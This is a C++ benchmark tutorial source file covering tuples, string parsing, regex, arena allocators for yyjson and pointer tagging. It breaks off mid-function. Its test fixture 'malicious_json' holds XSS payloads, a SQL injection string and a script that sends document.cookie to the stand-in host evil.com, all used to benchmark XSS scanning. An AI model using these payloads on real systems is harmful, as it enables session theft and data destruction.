/**
 *  @brief  Tuples, ADTs, AoS against SoA, parsing, JSON, and allocators.
 *  @file   less_slow_04_structures.cpp
 *
 *  Chapter 04 of `less_slow.cpp`. Shared symbols live in `less_slow.hpp`;
 *  everything else is declared next to its first use, as in the original.
 */
#include "less_slow.hpp"

// ! Standard headers this chapter inherited from earlier ones before the
// ! split. The file declares its own includes next to first use, so these
// ! are only the ones it never declared.
#include <algorithm>
#include <cmath>
#include <coroutine>
#include <cstdint>
#include <cstdlib>
#include <execution>
#include <filesystem>
#include <fstream>
#include <functional>
#include <iterator>
#include <new>
#include <numeric>
#include <ranges>
#include <string>
#include <thread>
#include <utility>
#include <vector>

#pragma region - Structures, Tuples, ADTs, AOS, SOA

#pragma region Continuous Memory

/**
 *  It's a blessing if one can just use lazy processing, but realistically,
 *  every program needs memory and it's layout and used structures matter.
 *
 *  Algebraic Data Types (ADTs) are one of the most sought-after features in
 *  modern programming languages. They allow you to define complex data types
 *  by combining simpler ones.
 *
 *  In C, the only way to achieve that is by combining `stuct` and `union` types.
 *  In C++, the Standard Library provides `std::variant`, `std::tuple`, `std::pair`,
 *  `std::optional`, and many other types that can be used to create ADTs.
 *
 *  Common sense suggests that there should be no performance degradation from
 *  using the library types. Well, how hard can it be to implement a `std::pair`?
 *  StackOverflow has 5 answers to a similar question - all 5 are wrong.
 *
 *  @see StackOverflow discussion:
 *  https://stackoverflow.com/questions/3607352/struct-with-2-cells-vs-stdpair
 *
 *  Let's compare the performance of `std::pair` with a custom `pair_t` structure,
 *  made of the same two elements, also named boringly - `first` and `second`.
 */
#include <tuple> // `std::tuple`

static void packaging_custom_pairs(bm::State &state) {
    struct pair_t {
        int first;
        float second;
    };
    std::vector<pair_t> a, b;
    a.resize(1'000'000);
    for (auto _ : state) bm::DoNotOptimize(b = a);
}

BENCHMARK(packaging_custom_pairs)->MinTime(2);

static void packaging_stl_pair(bm::State &state) {
    std::vector<std::pair<int, float>> a, b;
    a.resize(1'000'000);
    for (auto _ : state) bm::DoNotOptimize(b = a);
}

BENCHMARK(packaging_stl_pair)->MinTime(2);

static void packaging_stl_tuple(bm::State &state) {
    std::vector<std::tuple<int, float>> a, b;
    a.resize(1'000'000);
    for (auto _ : state) bm::DoNotOptimize(b = a);
}

BENCHMARK(packaging_stl_tuple)->MinTime(2);

/**
 *  Over @b 600 microseconds for STL variants vs @b 488 for the naive baseline that
 *  avoids STL entirely.
 *
 *  Why? With the `std::pair` in its way `std::vector` can't realize that the actual
 *  contents are trivially copyable and can be moved around without any overhead.
 *
 *  @see Reddit discussion: https://www.reddit.com/r/cpp/comments/ar4ghs/stdpair_disappointing_performance/
 */
#if !defined(_MSC_VER)
static_assert(!std::is_trivially_copyable_v<std::pair<int, float>>);
#endif
static_assert(!std::is_trivially_copyable_v<std::tuple<int, float>>);

/**
 *  Coming from high-level type-punned languages, some junior developers are inclined
 *  to use `std::vector<std::any>` objects to define generic sequences. That's a horrible
 *  practice.
 */
#include <any> // `std::any`

static void packaging_stl_any(bm::State &state) {
    std::vector<std::any> a, b;
    a.resize(1'000'000);
    std::generate(a.begin(), a.end(), [] { return std::any(std::pair<int, float> {}); });
    for (auto _ : state) bm::DoNotOptimize(b = a);
}

BENCHMARK(packaging_stl_any)->MinTime(2);

/**
 *  Wrapping our STL pairs into `std::any` 10x the latency from 600 microseconds to 6 milliseconds.
 *  It's a design shortcut that almost always leads to a @b technical_debt, and coincidentally, can
 *  make your code 10x slower.
 */

#pragma endregion // Continuous Memory

#pragma region Strings, Parsing, and Regular Expressions

/**
 *  Many string libraries, including STL, Folly, and StringZilla, use a technique
 *  called "Small String Optimization" (SSO). It's a way to store small strings
 *  directly inside the string object, avoiding dynamic memory allocation.
 *
 *  Even though the `std::string::string(size_t, char)` constructor is not explicitly
 *  exception-safe, if you only use it for small strings, it won't throw a `bad_alloc`.
 *
 *  You empirically determine the capacity of the SSO buffer by running this benchmark.
 *  In `libstdc++` in GCC 13 it will be 15 bytes, while `sizeof(std::string)` is 32 bytes.
 *  In `libc++` in Clang 17 it will be 22 bytes, while `sizeof(std::string)` is 24 bytes.
 *  In StringZilla it is 22 bytes, while `sizeof(sz::string)` is 32 bytes.
 *
 *  @see "The strange details of std::string at Facebook"
 *       by Nicholas Ormrod at CppCon 2016: https://youtu.be/kPR8h4-qZdk
 *  @see Small String Optimization in StringZilla:
 *       https://github.com/ashvardanian/stringzilla?tab=readme-ov-file#memory-ownership-and-small-string-optimization
 */

static void construct_string(bm::State &state) {
    std::size_t length = static_cast<std::size_t>(state.range(0));
    for (auto _ : state) bm::DoNotOptimize(std::string(length, 'x'));
}

// clang-format off
BENCHMARK(construct_string)
    ->Arg(7)->Arg(8)->Arg(15)->Arg(16)
    ->Arg(22)->Arg(23)->Arg(24)->Arg(25)
    ->Arg(31)->Arg(32)->Arg(33)
    ->Name("construct_string/length=");
// clang-format on

/**
 *  One of the most common practical tasks in programming is parsing text.
 *  Even with `std::string` Small String Optimization, it's still wiser to use
 *  simpler structures, like the C++17 `std::string_view`, for read-only access.
 *
 *  Still, `std::string_view` and `std::string` both have very limited API and
 *  are notoriously slow. Even splitting/tokenizing a string is non-trivial
 *  frequently debated topic.
 *
 *  @see Stack Overflow discussion:
 *       https://stackoverflow.com/questions/236129/how-do-i-iterate-over-the-words-of-a-string
 *
 *  Let's try to parse a typical NIX-style config file with key-value pairs,
 *  averaging the results for a short and a long configuration text.
 */
static constexpr std::string_view short_config_text =    //
    "# This is a comment line\r\n"                       // Windows newline
    "host : example.com\n"                               // Posix newline
    "\n"                                                 // ... and a typical empty line
    "port: 8080\r"                                       // Commodore newline
    " # Tricky comment with a : colon in the middle\n\r" // Accorn newline
    "\tpath :/api/v1";                                   // No trailing newline!

LESS_SLOW_ALWAYS_INLINE bool is_newline(char c) noexcept { return c == '\n' || c == '\r'; }

LESS_SLOW_ALWAYS_INLINE std::string_view strip_spaces(std::string_view text) noexcept {
    // Trim leading whitespace
    while (!text.empty() && std::isspace(text.front())) text.remove_prefix(1);
    // Trim trailing whitespace
    while (!text.empty() && std::isspace(text.back())) text.remove_suffix(1);
    return text;
}

template <typename callback_type_, typename predicate_type_>
inline void split(std::string_view str, predicate_type_ &&is_delimiter, callback_type_ &&callback) noexcept {
    std::size_t pos = 0;
    while (pos < str.size()) {
        auto const next_pos = std::find_if(str.begin() + pos, str.end(), is_delimiter) - str.begin();
        callback(str.substr(pos, next_pos - pos));
        pos = static_cast<std::size_t>(next_pos) == str.size() ? str.size() : next_pos + 1;
    }
}

inline std::pair<std::string_view, std::string_view> split_key_value(std::string_view line) noexcept {
    // Find the first colon (':'), which we treat as the key/value boundary
    auto pos = line.find(':');
    if (pos == std::string_view::npos) return {};
    // Trim key and value separately
    auto key = strip_spaces(line.substr(0, pos));
    auto value = strip_spaces(line.substr(pos + 1));
    // Store them in a pair
    return std::make_pair(key, value);
}

void config_parse_stl(std::string_view config_text, std::vector<std::pair<std::string, std::string>> &settings) {
    split(config_text, is_newline, [&settings](std::string_view line) {
        line = strip_spaces(line);
        if (line.empty() || line.front() == '#') return; // Skip empty lines or comments
        auto [key, value] = split_key_value(line);
        if (key.empty() || value.empty()) return; // Skip invalid lines
        settings.emplace_back(key, value);
    });
}

void parse_stl(bm::State &state, std::string_view config_text) {
    std::size_t pairs = 0, bytes = 0;
    std::vector<std::pair<std::string, std::string>> settings;
    for (auto _ : state) {
        settings.clear();
        config_parse_stl(config_text, settings);
        bm::DoNotOptimize(settings);
        pairs += settings.size();
        bytes += config_text.size();
    }
    state.SetBytesProcessed(bytes);
    state.counters["pairs/s"] = bm::Counter(pairs, bm::Counter::kIsRate);
}

/**
 *  The STL's `std::ranges::views::split` won't compile with a predicate lambda,
 *  but Eric Niebler's `ranges-v3` library has a `ranges::view::split_when` that does.
 *  It is also compatible with C++14 and newer, so we don't need C++20.
 */
#include <range/v3/view/filter.hpp>
#include <range/v3/view/split_when.hpp>
#include <range/v3/view/transform.hpp>

void config_parse_ranges(std::string_view config_text, std::vector<std::pair<std::string, std::string>> &settings) {
    namespace rv = ranges::views;
    auto lines =                     //
        config_text |                //
        rv::split_when(is_newline) | //
        rv::transform([](auto &&subrange) {
            // We need to transfrom a sequence of characters back into string-views!
            // https://stackoverflow.com/a/48403210/2766161
            auto const size = ranges::distance(subrange);
            // `&*subrange.begin()` is UB if the range is empty:
            return size ? std::string_view(&*subrange.begin(), size) : std::string_view();
        }) |
        rv::transform(strip_spaces) |
        // Skip comments and empty lines
        rv::filter([](std::string_view line) { return !line.empty() && line.front() != '#'; }) |
        rv::transform(split_key_value) |
        // Skip invalid lines
        rv::filter([](auto &&kv) { return !kv.first.empty() && !kv.second.empty(); });
    for (auto [key, value] : std::move(lines)) settings.emplace_back(key, value);
}

void parse_ranges(bm::State &state, std::string_view config_text) {
    std::size_t pairs = 0, bytes = 0;
    std::vector<std::pair<std::string, std::string>> settings;
    for (auto _ : state) {
        settings.clear();
        config_parse_ranges(config_text, settings);
        bm::DoNotOptimize(settings);
        pairs += settings.size();
        bytes += config_text.size();
    }
    state.SetBytesProcessed(bytes);
    state.counters["pairs/s"] = bm::Counter(pairs, bm::Counter::kIsRate);
}

#include <stringzilla/stringzilla.hpp>

void config_parse_sz(std::string_view config_text, std::vector<std::pair<std::string, std::string>> &settings) {
    namespace sz = ashvardanian::stringzilla;

    auto newlines = sz::byteset({'\r', '\n'});
    auto whitespaces = sz::whitespaces_set();

    for (sz::string_view line : sz::string_view {config_text}.split(newlines)) {
        line = line.strip(whitespaces);
        if (line.empty() || line.front() == '#') continue; // Skip empty lines or comments
        auto [key, delimiter, value] = line.partition(':');
        key = key.strip(whitespaces);
        value = value.strip(whitespaces);
        if (key.empty() || value.empty()) continue; // Skip invalid lines
        settings.emplace_back(key, value);
    }
}

void parse_sz(bm::State &state, std::string_view config_text) {
    std::size_t pairs = 0, bytes = 0;
    std::vector<std::pair<std::string, std::string>> settings;
    for (auto _ : state) {
        settings.clear();
        config_parse_sz(config_text, settings);
        bm::DoNotOptimize(settings);
        pairs += settings.size();
        bytes += config_text.size();
    }
    state.SetBytesProcessed(bytes);
    state.counters["pairs/s"] = bm::Counter(pairs, bm::Counter::kIsRate);
}

BENCHMARK_CAPTURE(parse_stl, short_, short_config_text)->MinTime(2);
BENCHMARK_CAPTURE(parse_ranges, short_, short_config_text)->MinTime(2);
BENCHMARK_CAPTURE(parse_sz, short_, short_config_text)->MinTime(2);

/**
 *  How big can the difference be? Surely, SIMD is only relevant for Big Data?
 *  On the tiny config with just 3 fields and under 100 bytes in total:
 *
 *  - `parse_stl`:    @b 163 ns
 *  - `parse_ranges`: @b 720 ns
 *  - `parse_sz`:     @b 150 ns
 *
 *  How about larger files?
 */

static constexpr std::string_view long_config_text = R"(
# Server Configuration
server_primary_api_host_for_production_eu_west_1: main-api-primary-prod-eu-west-1.company.internal
server_secondary_api_host_for_production_eu_west_1: backup-api-secondary-prod-eu-west-1.company.internal
server_secure_tcp_port_for_https_communication: 443
server_base_path_for_data_access_layer_v2: /services/v2/resource/data-access-layer
server_connection_timeout_in_milliseconds: 180000

# Database Configuration
database_host_for_production_eu_west_1: db-prod-eu-west-1.cluster.company.internal
database_port_for_relational_engine: 3306
database_username_for_api_analytics_service: api_service_user
database_password_for_secure_authentication: 8kD3jQ!9Fs&2P
database_name_for_enterprise_analytics_and_reporting: analytics_reporting

# Logging Configuration
log_file_path_for_production_api_services: /var/log/api/prod/services/access.log
log_rotation_strategy_based_on_size_and_time: size_based
log_retention_period_in_days_for_archived_logs: 30
log_format_for_detailed_service_events: text

# Feature Toggles
feature_toggle_for_new_auth_flow: enabled
feature_toggle_for_legacy_support_mode: disabled
feature_toggle_for_dark_mode_experimentation: enabled
feature_toggle_for_multitenant_optimizations: enabled

# Monitoring Configuration
monitoring_metrics_endpoint_for_production_v2: metrics.company.com/v2/ingest
monitoring_alerting_thresholds_for_critical_warning_info: critical:90,warning:75,info:50
monitoring_dashboard_url_for_production_insights: https://dashboard.company.com/api/monitoring/prod
)";

BENCHMARK_CAPTURE(parse_stl, long_, long_config_text)->MinTime(2);
BENCHMARK_CAPTURE(parse_ranges, long_, long_config_text)->MinTime(2);
BENCHMARK_CAPTURE(parse_sz, long_, long_config_text)->MinTime(2);

/**
 *  The gap widens:
 *
 *  - `parse_stl`:    @b 1'591 ns
 *  - `parse_ranges`: @b 11'883 ns
 *  - `parse_sz`:     @b 1'182 ns
 *
 *  Sadly, oftentimes, the developers are too lazy to write a parser,
 *  and use Regular Expressions as a shortcut. Composing a RegEx pattern
 *  for our task, we should match 2 groups of characters - the key and the value.
 *  Those form a single line, with a mandatory colon (':') separator and optional
 *  whitespaces between tokens.
 *
 *  - line start + optional whitespace: `^\s*`
 *  - capturing the key: `([^#:\s]+)`
 *  - optional whitespace + colon + optional whitespace: `\s*:\s*`
 *  - capturing the value: `([^#:\s]+)`
 *  - optional trailing whitespace: `\s*$`
 *
 *  All together: `^\s*([^#:\s]+)\s*:\s*([^#:\s]+)\s*$`
 *  You can try unpacking it on RegEx101.com: https://regex101.com/
 */
#include <regex>

static constexpr std::string_view regex_for_config = R"(^\s*([^#:\s]+)\s*:\s*([^#:\s]+)\s*$)";

void config_parse_regex(std::string_view config_text, std::vector<std::pair<std::string, std::string>> &settings,
                        std::regex const &regex_fsm) {
    auto begin_ptr = config_text.data();
    auto end_ptr = begin_ptr + config_text.size();

    // Use `std::cregex_iterator` to find all non-overlapping matches
    // across multiple lines. We rely on "multiline" mode to treat
    // ^ and $ as line boundaries.
    std::cregex_iterator it(begin_ptr, end_ptr, regex_fsm);
    std::cregex_iterator end_it;

    // For each match, capture the "key" and "value" groups.
    // Group 0 is the full match, 1 and 2 are our key and value.
    for (; it != end_it; ++it) {
        std::cmatch const &match = *it;
        std::string key = match.str(1);
        std::string value = match.str(2);
        settings.emplace_back(std::move(key), std::move(value));
    }
}

void parse_regex(bm::State &state, std::string_view config_text) {
    std::size_t pairs = 0, bytes = 0;
    std::vector<std::pair<std::string, std::string>> settings;

    // Prefer multiline mode so ^ and $ anchor to line breaks...
    auto regex_options = std::regex_constants::ECMAScript;
    // ... but MSVC does not define `std::regex_constants::multiline` yet!
#if !defined(_MSC_VER)
    regex_options |= std::regex_constants::multiline;
#endif
    // Construct the regex only once. Compilation is expensive!
    // BTW, there is still no `std::string_view` constructor 🤦‍♂️
    std::regex regex_fsm(regex_for_config.data(), regex_for_config.size(), regex_options);

    for (auto _ : state) {
        settings.clear();
        config_parse_regex(config_text, settings, regex_fsm);
        bm::DoNotOptimize(settings);
        pairs += settings.size();
        bytes += config_text.size();
    }
    state.SetBytesProcessed(bytes);
    state.counters["pairs/s"] = bm::Counter(pairs, bm::Counter::kIsRate);
}

BENCHMARK_CAPTURE(parse_regex, short_, short_config_text)->MinTime(2);
BENCHMARK_CAPTURE(parse_regex, long_, long_config_text)->MinTime(2);

/**
 *  Assuming our patterns are known ahead of time, we can use C++ meta-programming
 *  for compile-time regex generation using expression templates, emitting an
 *  Assembly that is much more similar to the hand-written specialized parser,
 *  than a generic regex engine.
 *
 *  @see "Compile Time Regular Expressions" by Hana Dusíková at CppCon 2018:
 *       https://youtu.be/QM3W36COnE4
 */
#include <ctre.hpp>

#if defined(__cpp_consteval)
consteval auto regex_for_config_ctre() { return ctre::multiline_search_all<R"(^\s*([^#:\s]+)\s*:\s*([^#:\s]+)\s*?$)">; }
#else
constexpr auto regex_for_config_ctre() { return ctre::multiline_search_all<R"(^\s*([^#:\s]+)\s*:\s*([^#:\s]+)\s*?$)">; }
#endif

void config_parse_ctre(std::string_view config_text, std::vector<std::pair<std::string, std::string>> &settings) {
    // ! CTRE isn't currently handling the `$` anchor correctly.
    // ! The current workaround is to add `?` to the last whitespace group.
    // ! https://github.com/hanickadot/compile-time-regular-expressions/issues/334#issuecomment-2571614075
    constexpr auto regex_fsm = regex_for_config_ctre();
    for (auto match : regex_fsm(config_text)) {
        std::string_view key = match.get<1>().to_view();
        std::string_view value = match.get<2>().to_view();
        settings.emplace_back(key, value);
    }
}

void parse_ctre(bm::State &state, std::string_view config_text) {
    std::size_t pairs = 0, bytes = 0;
    std::vector<std::pair<std::string, std::string>> settings;

    for (auto _ : state) {
        settings.clear();
        config_parse_ctre(config_text, settings);
        bm::DoNotOptimize(settings);
        pairs += settings.size();
        bytes += config_text.size();
    }
    state.SetBytesProcessed(bytes);
    state.counters["pairs/s"] = bm::Counter(pairs, bm::Counter::kIsRate);
}

BENCHMARK_CAPTURE(parse_ctre, short_, short_config_text)->MinTime(2);
BENCHMARK_CAPTURE(parse_ctre, long_, long_config_text)->MinTime(2);

/**
 *  Aggregating the results for the short and long config files with
 *  hand-crafted and RegEx-based parsers, we get:
 *
 *  - `parse_stl`:    @b 163 ns     @b 1'591 ns
 *  - `parse_ranges`: @b 720 ns     @b 11'883 ns
 *  - `parse_sz`:     @b 150 ns     @b 1'182 ns
 *  - `parse_regex`:  @b 2'200 ns   @b 22'247 ns
 *  - `parse_ctre`:   @b 228 ns     @b 5'500 ns
 *
 *  As one can see, CTRE and expression-templates in general, are an
 *  exceptionally robust option, if you don't want to write a parser
 *  by hand.
 */

#pragma endregion // Strings, Parsing, and Regular Expressions

#pragma region JSON, Allocators, and Designing Complex Containers

/**
 *  There are several well-known libraries for JSON parsing in C/C++.
 *  The most popular is Niels Lohmann's `nlohmann::json`.
 *  The fastest for large inputs is Daniel Lemire's `simdjson`, which uses SIMD.
 *  The most portable is likely @ibireme's `yyjson`, implemented in pure C.
 *
 *  All of them are fairly simple to use, but even with the simplest tools,
 *  most developers never use them "correctly". One of the first things I recommend
 *  looking at with custom data-structures is how they handle memory allocations and
 *  checking the ability to @b override the default @b allocator.
 *
 *  For example, when processing network packets, we know the Maximum Transmission
 *  Unit @b (MTU) of the underlying protocol. So the payload of a single a message
 *  will never exceed the MTU size itself, which are well known for common protocols:
 *
 *  - Link Layer:
 *      - Ethernet: @b 1500 bytes, or 9000 bytes with Jumbo Frames
 *      - 802.11 Wi-Fi: 2304 bytes excluding headers, often reduced to 1500 bytes
 *        for compatibility with Ethernet
 *      - InfiniBand: configurable between 256, 512, 1024, 2048, and @b 4096 bytes
 *  - Network Layer:
 *      - IPv4: 576 to 1500 bytes with Path MTU Discovery
 *      - IPv6: 1280 to 1500 bytes with Path MTU Discovery
 *  - Transport Layer:
 *      - TCP: normally up to 1460 bytes of payload, subtracting 20 bytes for the
 *        IP header and 20 bytes for the TCP header from the most common 1500 bytes
 *        of Ethernet MTU
 *      - RDMA: normally 4096, when operating over InfiniBand
 *
 *  So, in theory we could benefit greatly from keeping a tiny local arena
 *  for parsing and introspecting network traffic. Let's try and do this with the
 *  C and C++ libraries, enumerating all of the JSON sub-objects in a single packet,
 *  and checking for malicious scripts, like a Cross-Site Scripting (XSS) attack:
 *
 *      { "comment": "<script>alert('XSS')</script>" }
 */
#include <cstring> // `std::memset`, `std::memmove`

static constexpr std::string_view valid_json = R"({
    "meta": { "id": 42, "valid": true, "coordinates": [ 0.0, 0.0 ], "nesting": [ [ [ null ] ] ] },
    "greetings": [
        { "language": "English", "text": "Hello there! How are you doing on this sunny day?" },
        { "language": "日本語", "text": "こんにちは！今日は晴れていますが、お元気ですか？" },
        { "language": "Español", "text": "Hola a todos, ¿cómo estáis hoy tan soleado?" }
    ]
})";

static constexpr std::string_view invalid_json = R"({
    "meta": { "id": 42, "valid": true, "coordinates": [ 1.234, 5.678 ], "nesting": [ [ [ null ] ] ] },
    "greetings": [
        { "language": "English", "text": "Hello there! How are you doing on this sunny day?" },
        { "language": "日本語", "text": "こんにちは！今日は晴れていますが、お元気ですか？" },
        { "language": "Español", "text": "Hola a todos, ¿cómo estáis hoy tan soleado?" }
    ],
    "source": "127.0.0.1, // no inline comments in vanilla JSON!
})"; // Missing closing quote, inline comment, and trailing comma - pick your poison 😁

static constexpr std::string_view malicious_json = R"({
    "meta": { "id": "<script>alert(document.cookie)</script>", "valid": true, "nesting": [ [ [ null ] ] ] },
    "greetings": [
        { "language": "English", "text": "Hello there! <img src=x onerror='alert(1)'>" },
        { "language": "HTML", "text": "<iframe src='javascript:alert(`XSS`)'></iframe>" },
        { "language": "SQL", "text": "'; DROP TABLE users; --" }
    ],
    "comment": "<script>var xhr = new XMLHttpRequest(); xhr.open('GET', 'https://evil.com/steal?cookie=' + document.cookie);</script>"
})"; // SQL injection, XSS, and a cookie-stealing script while we're at it 😁

static constexpr std::string_view packets_json[3] = {valid_json, invalid_json, malicious_json};

struct arena_t {
    static constexpr std::size_t capacity_k = 4096;
    alignas(64) std::byte buffer[capacity_k];

    /// The offset (in bytes) of the next free location
    std::size_t total_allocated = 0;
    /// The total bytes "freed" so far
    std::size_t total_reclaimed = 0;
    /// The total number of unique allocations before a reset
    std::size_t unique_allocs = 0;
    // The maximum number of bytes allocated at once
    std::size_t max_alloc_size = 0;
};

/**
 *  @brief Allocates a new chunk of `size` bytes from the arena.
 *  @return The new pointer or `nullptr` if OOM.
 */
inline std::byte *allocate_from_arena(arena_t &arena, std::size_t size) noexcept {
    if (arena.total_allocated + size > arena_t::capacity_k) return nullptr; // Not enough space
    std::byte *ptr = arena.buffer + arena.total_allocated;
    arena.total_allocated += size;
    arena.unique_allocs++;
    arena.max_alloc_size = std::max(arena.max_alloc_size, size);
    return ptr;
}

/**
 *  @brief Deallocates a chunk of memory previously allocated from the arena.
 *      This implementation does not "reuse" partial free space unless everything is freed.
 */
inline void deallocate_from_arena(arena_t &arena, std::byte *ptr, std::size_t size) noexcept {
    // Check if ptr is within the arena
    std::byte *start = arena.buffer;
    std::byte *end = arena.buffer + arena_t::capacity_k;
    if (ptr < start || ptr >= end) return; // Invalid pointer => no-op
    arena.total_reclaimed += size;
    // Reset completely if fully reclaimed
    if (arena.total_allocated == arena.total_reclaimed)
        arena.total_allocated = 0, arena.total_reclaimed = 0, arena.unique_allocs = 0, arena.max_alloc_size = 0;
}

/**
 *  @brief Reallocates `ptr` to have `new_size` bytes. The old size was `old_size`.
 *      If `ptr` is the last chunk allocated, and there's room to grow in place, just expands.
 *      Otherwise, do allocates, copies, and frees.
 *  @return The new pointer or `nullptr` if OOM.
 */
inline std::byte *reallocate_from_arena( //
    arena_t &arena, std::byte *ptr, std::size_t old_size, std::size_t new_size) noexcept {
    if (!ptr) return allocate_from_arena(arena, new_size); //  A fresh allocation

    // This is effectively a `free` operation
    if (new_size == 0) {
        deallocate_from_arena(arena, ptr, old_size);
        return nullptr;
    }

    std::byte *end_of_this_chunk = ptr + old_size;
    std::byte *arena_end = arena.buffer + arena.total_allocated;
    bool is_last_chunk = end_of_this_chunk == arena_end;

    if (is_last_chunk) {
        // Expand in-place if there's enough room
        std::size_t offset = static_cast<std::size_t>(ptr - arena.buffer);
        std::size_t required_space = offset + new_size;
        if (required_space <= arena_t::capacity_k) {
            // We can grow (or shrink) in place
            arena.total_allocated = required_space;
            return ptr;
        }
    }

    // If we can't grow in place, do: allocate new + copy + free old
    std::byte *new_ptr = allocate_from_arena(arena, new_size);
    if (!new_ptr) return nullptr; // Out of memory

    // Copy the old data
    std::memmove(new_ptr, ptr, std::min(old_size, new_size));
    deallocate_from_arena(arena, ptr, old_size);
    return new_ptr;
}

#define YYJSON_DISABLE_WRITER 1          // Faster compilation & smaller binary
#define YYJSON_DISABLE_UTILS 1           // Faster compilation & smaller binary
#define YYJSON_DISABLE_UTF8_VALIDATION 1 // Faster runtime, but may not be fair
#include <yyjson.h>                      // `yyjson` library

bool contains_xss_in_yyjson(yyjson_val *node) noexcept {
    if (!node) return false;

    // Handle dictionary-like objects
    if (yyjson_is_obj(node)) {
        size_t idx, max;
        yyjson_val *key, *val;
        yyjson_obj_foreach(node, idx, max, key, val) {
            if (contains_xss_in_yyjson(val)) return true;
        }
        return false;
    }
    // Handle array
    else if (yyjson_is_arr(node)) {
        yyjson_val *val;
        yyjson_arr_iter iter = yyjson_arr_iter_with(node);
        while ((val = yyjson_arr_iter_next(&iter)))
            if (contains_xss_in_yyjson(val)) return true;
        return false;
    }
    // Handle string values
    else if (yyjson_is_str(node)) {
        std::string_view value(yyjson_get_str(node), yyjson_get_len(node));
        return value.find("<script>alert('XSS')</script>") != std::string_view::npos;
    }
    else { return false; }
}

/**
 *  `yyjson` does not only allows to override the allocator, but also passes a context object down:
 *
 *      void *(* malloc)(void *ctx, size_t size)
 *      void *(* realloc)(void *ctx, void *ptr, size_t old_size, size_t size)
 *      void (* free)(void *ctx, void *ptr)
 *
 *  It's @b almost perfect, except for one thing: the `free` doesn't receive the size of the block,
 *  so you must do bookkeeping yourself!
 *
 *  @see YYJSON allocators: https://ibireme.github.io/yyjson/doc/doxygen/html/structyyjson__alc.html
 */
yyjson_alc yyjson_wrap_arena_prepend(arena_t &arena) noexcept {
    yyjson_alc alc;
    alc.ctx = &arena;

    //? There is a neat trick that allows us to use a lambda as a
    //? C-style function pointer by using the unary `+` operator.
    //? Assuming our buffer is only 4 KB, a 16-bit unsigned integer is enough...
    using alc_size_t = std::uint16_t;
    alc.malloc = +[](void *ctx, size_t size_native) noexcept -> void * {
        alc_size_t size = static_cast<alc_size_t>(size_native);
        std::byte *result = allocate_from_arena(*static_cast<arena_t *>(ctx), size + sizeof(alc_size_t));
        if (!result) return nullptr;
        std::memcpy(result, &size, sizeof(alc_size_t));
        return (void *)(result + sizeof(alc_size_t));
    };
    alc.realloc = +[](void *ctx, void *ptr, size_t old_size_native, size_t size_native) noexcept -> void * {
        alc_size_t old_size = static_cast<alc_size_t>(old_size_native);
        alc_size_t size = static_cast<alc_size_t>(size_native);
        std::byte *start = static_cast<std::byte *>(ptr) - sizeof(alc_size_t);
        std::byte *new_start = reallocate_from_arena( //
            *static_cast<arena_t *>(ctx), start,      //
            old_size + sizeof(alc_size_t), size + sizeof(alc_size_t));
        if (!new_start) return nullptr;
        // Don't forget to increment the size if the pointer was reallocated
        std::memcpy(new_start, &size, sizeof(alc_size_t));
        return (void *)(new_start + sizeof(alc_size_t));
    };
    alc.free = +[](void *ctx, void *ptr) noexcept -> void {
        std::byte *start = static_cast<std::byte *>(ptr) - sizeof(alc_size_t);
        alc_size_t size;
        std::memcpy(&size, start, sizeof(alc_size_t));
        deallocate_from_arena(*static_cast<arena_t *>(ctx), start, size + sizeof(alc_size_t));
    };
    return alc;
}

/**
 *  There is also an even cooler way to allocate memory! @b Pointer-tagging! 🏷️
 *  64-bit address space is a lie! Many systems only use 48 bits for addresses,
 *  some even less. So, we can use the remaining bits to store metadata about
 *  the allocated block, like its size, or the arena it came from.
 *
 *  On x86, for example, calling @b `lscpu` will show:
 *
 *      Architecture:             x86_64
 *          CPU op-mode(s):         32-bit, 64-bit
 *          Address sizes:          46 bits physical, 48 bits virtual
 *          Byte Order:             Little Endian
 *
 *  48-bit virtual addressing allows mapping up to @b 256-TiB of virtual space,
 *  leaving 16 bits for metadata. But there is a catch! On every OS and CPU vendor,
 *  the mechanic is different. On Intel-based Linux systems, for example, the
 *  feature is called "Linear Address Masking" or @b LAM for short. It has 2 modes:
 *
 *  - LAM_U57: 57-bit addresses with a 5-level TLB, 7 bits for metadata in @b [57:62]
 *  - LAM_U48: 48-bit addresses with a 4-level TLB, 15 bits for metadata in @b [48:62]
 *
 *  The Linux kernel itself has to be compiled with LAM support, and the feature must
 *  also be enabled for the current running process. The bit #63 can't be touched!
 *  Nightmare, and it doesn't get better 😱
 *
 *  On AMD, a similar feature is called "Upper Address Ignore" @b (UAI) and exposes
 *  7 bits for metadata @b [57:62].
 *
 *  On Armv8-A there is a Top Byte Ignore @b (TBI) mode, that frees 8 bits for such
 *  metadata, and on Armv8.5-A there is a Memory Tagging Extension @b (MTE) that
 *  allows software to access a 4-bit allocation tag in bits @b [56:59], the lower
 *  nibble of the top byte of the address.
 *
 *  @see "Support for Intel's Linear Address Masking" on Linux Weekly News:
 *       https://lwn.net/Articles/902094/
 *  @see "AMD Posts New Linux Code For Zen 4's UAI Feature" on Phoronix:
 *       https://www.phoronix.com/news/AMD-Linux-UAI-Zen-4-Tagging
 *  @see "Memory Tagging Extension (MTE) in AArch64 Linux" in the Kernel docs:
 *       https://docs.kernel.org/6.5/arch/arm64/memory-tagging-extension.html
 */

#if defined(__x86_64__) && defined(__linux__)
#include <sys/syscall.h> // `SYS_arch_prctl`
static bool enable_pointer_tagging(unsigned long bits = 1) noexcept {
    // The argument is required number of tag bits.
    // It is rounded up to the nearest LAM mode that can provide it.
    // For now only LAM_U57 is supported, with 6 tag bits.
    // ! This requires kernel 6.2 or newer.
    int _ARCH_ENABLE_TAGGED_ADDR = 0x4002;
    return syscall(SYS_arch_prctl, _ARCH_ENABLE_TAGGED_ADDR, bits) == 0;
}
#else
static bool enable_pointer_tagging(unsigned long = 0) noexcept { return false; }
#endif

template <int start_bit_ = 48, int end_bit_ = 62>
inline void *pointer_tag(void *ptr, std::uint16_t tag) noexcept {
    static_assert(start_bit_ <= end_bit_);
    // Number of bits available for the tag:
    constexpr int bits_count = end_bit_ - start_bit_ + 1;
    static_assert(bits_count <= 16, "We only store up to 16 bits in that range (std::uint16_t).");
    // Convert pointer to a 64-bit integer:
    std::uint64_t val = reinterpret_cast<std::uint64_t>(ptr);
    // Create a mask that clears the bits in [start_bit_ .. end_bit_].
    std::uint64_t const clear_mask = ~(((1ULL << bits_count) - 1ULL) << start_bit_);
    val &= clear_mask;
    // Insert our tag into those bits:
    std::uint64_t const tag_val = (static_cast<std::uint64_t>(tag) & ((1ULL << bits_count) - 1ULL)) << start_bit_;
    val |= tag_val;
    return reinterpret_cast<void *>(val);
}

template <int start_bit_ = 48, int end_bit_ = 62>
inline std::pair<void *, std::uint16_t> pointer_untag(void *ptr) noexcept {
    static_assert(start_bit_ <= end_bit_);
